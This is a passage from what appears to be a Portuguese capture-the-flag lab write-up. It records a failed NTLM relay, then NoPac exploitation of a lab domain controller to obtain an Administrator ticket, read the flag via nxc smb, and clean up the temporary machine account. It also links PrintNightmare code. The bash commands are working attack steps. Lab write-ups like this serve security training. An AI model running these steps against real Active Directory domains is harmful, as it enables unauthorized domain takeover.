Os três hosts avaliados aparentaram `signing: False`. A pergunta aceitou o nome do **controlador de domínio**, alvo do relay descrito na etapa seguinte, e não uma lista de todos os hosts sem assinatura.

Resposta: `DC-...`

### Tarefa 47, pergunta 1 - relay

O relay NTLM descrito pela sala foi testado, mas não produziu uma sessão utilizável nesta instância. O fluxo automático esperado a partir de S-SRV02 não chegou ao listener. Em uma tentativa **separada**, a coerção da conta `DC$` para LDAP encontrou um cliente que solicitou signing; o serviço LDAPS também encerrou o handshake TLS. Esses resultados **não provam**, por si sós, que o servidor LDAP exige signing. A rota que alcançou o DC foi NoPac, testada após o pivô e com a credencial de domínio obtida na Tarefa 36.

Antes de qualquer modificação, o [scanner de NoPac](https://github.com/Ridter/noPac/blob/main/scanner.py) consultou a quota de contas de máquina e pediu dois TGTs, um com PAC e outro sem PAC. Nesta instância, a quota era 10 e os tamanhos foram 1442 e 685 bytes. Essa diferença sugeriu exposição; apenas a etapa seguinte confirmou a exploração. O scanner não cria nem renomeia objetos do AD.

```bash
git clone --depth 1 https://github.com/Ridter/noPac.git /tmp/holo-nopac-scan
export WATAMET_PASS='<SENHA_RECUPERADA_NA_TAREFA_36>'
python3 /tmp/holo-nopac-scan/scanner.py \
  "holo.live/watamet:$WATAMET_PASS" \
  -dc-ip 10.200.65.30 -use-ldap
```

Resposta: sem resposta textual neste campo.

### Tarefa 48, pergunta 1 - acesso privilegiado ao DC

O [NoPac](https://github.com/Ridter/noPac) explorou o KDC desta Network com **uma** conta de máquina temporária criada sob a quota do domínio. Antes de executar, confirme por LDAP que o nome escolhido ainda não existe e que o nome do DC sem `$` também está livre. A conta real `DC-SRV01$` deve existir. A execução abaixo usou `HLMNP27$` e uma senha temporária escolhida para a sessão; substitua o nome se houver colisão.

```bash
umask 077
mkdir -p /tmp/holo-nopac-run
cd /tmp/holo-nopac-run
export TEMP_COMPUTER='HLMNP27$'
export MACHINE_PASS='<SENHA_FORTE_TEMPORARIA_DA_CONTA_DE_MAQUINA>'

cat > check-names.py <<'PY'
import os
from ldap3 import Connection, NTLM, Server
from ldap3.utils.conv import escape_filter_chars

c = Connection(
    Server('10.200.65.30', port=389),
    user='HOLOLIVE\\watamet',
    password=os.environ['WATAMET_PASS'],
    authentication=NTLM,
    auto_bind=True,
)
for name in (os.environ['TEMP_COMPUTER'], 'DC-SRV01', 'DC-SRV01$'):
    c.search('DC=holo,DC=live',
             f'(sAMAccountName={escape_filter_chars(name)})',
             attributes=['sAMAccountName'])
    print(name, len(c.entries))
c.unbind()
PY
python3 check-names.py  # esperado antes: 0, 0, 1

python3 /tmp/holo-nopac-scan/noPac.py \
  "holo.live/watamet:$WATAMET_PASS" \
  -dc-ip 10.200.65.30 -dc-host DC-SRV01 \
  -domain-netbios HOLOLIVE \
  -target-name "$TEMP_COMPUTER" -new-pass "$MACHINE_PASS" \
  --impersonate Administrator -use-ldap
```

Nesta execução, o script criou a conta por SAMR, alterou temporariamente seu `sAMAccountName`, obteve o ticket e restaurou o nome. A exclusão automática da conta temporária falhou por permissão; a limpeza comprovada está abaixo. Não use `-no-add` sobre uma conta de máquina existente, pois redefinir sua senha pode romper a confiança do host. Também não foi preciso usar `-shell` nem `-dump` para ler a flag.

Resposta: sem resposta textual neste campo.

### Tarefa 48, pergunta 2 - flag do DC

O ccache gerado permitiu autenticação CIFS como Administrator. `nxc smb` confirmou acesso de administrador ao DC e leu a flag no Desktop; os clientes SMB e WMI testados separadamente retornaram `STATUS_MORE_PROCESSING_REQUIRED` com o mesmo ccache.

```bash
export KRB5CCNAME="$PWD/Administrator_DC-SRV01.holo.live.ccache"
nxc smb DC-SRV01.holo.live -k --use-kcache \
  --kdcHost 10.200.65.30 \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

Registre a flag na Tarefa 4, pergunta 8. Em seguida, remova a conta de máquina temporária. Nesta instância, a exclusão via SAMR com o ticket privilegiado funcionou:

```bash
impacket-addcomputer -delete -computer-name "$TEMP_COMPUTER" \
  -method SAMR -dc-host DC-SRV01.holo.live \
  -dc-ip 10.200.65.30 -k -no-pass holo.live/Administrator
```

Confirme por LDAP que `HLMNP27$` e o nome falsificado `DC-SRV01` não existem, enquanto `DC-SRV01$` continua presente. Se a restauração do nome falhar, identifique **o objeto temporário pelo CN** e restaure somente seu `sAMAccountName` antes de excluir; nunca altere o objeto real do controlador.

```bash
python3 check-names.py  # esperado depois: 0, 0, 1
```

Resposta: sem resposta textual neste campo.

### Tarefa 49 - conclusão

Registre todas as flags na Tarefa 4 e confirme 100% da sala. A verificação final desta instância mostrou a conta de máquina temporária removida, sem o nome falsificado e com o objeto real do DC preservado. Remova os arquivos PHP e as hives de S-SRV01 **enquanto o acesso HTTP ainda estiver disponível**, além da conta administradora local temporária do PC, dos ccaches, do clone NoPac e dos demais arquivos de análise da Kali. Restaure `/etc/hosts` do backup feito na preparação e desconecte a VPN da Network ao terminar. Nesta execução, o HTTP de S-SRV01 deixou de responder antes de ser possível confirmar a exclusão remota dos arquivos PHP e das hives; a Network temporária expira pelo timer.

```bash
sudo cp /tmp/holo-hosts.before /etc/hosts
sudo rm -f -- /tmp/holo-hosts.before
getent hosts DC-SRV01.holo.live
```

Resposta: sem resposta textual.

## Arquivos auxiliares

- [CVE-2021-1675.ps1](https://github.com/calebstewart/CVE-2021-1675/blob/main/CVE-2021-1675.ps1) - implementação `Invoke-Nightmare` usada na verificação de privilégio local do PC; copie-a apenas para a VM temporária do laboratório.
- [Ridter/noPac](https://github.com/Ridter/noPac) - scanner de quota/TGT e script usado para gerar um ticket CIFS privilegiado no controlador desta Network.
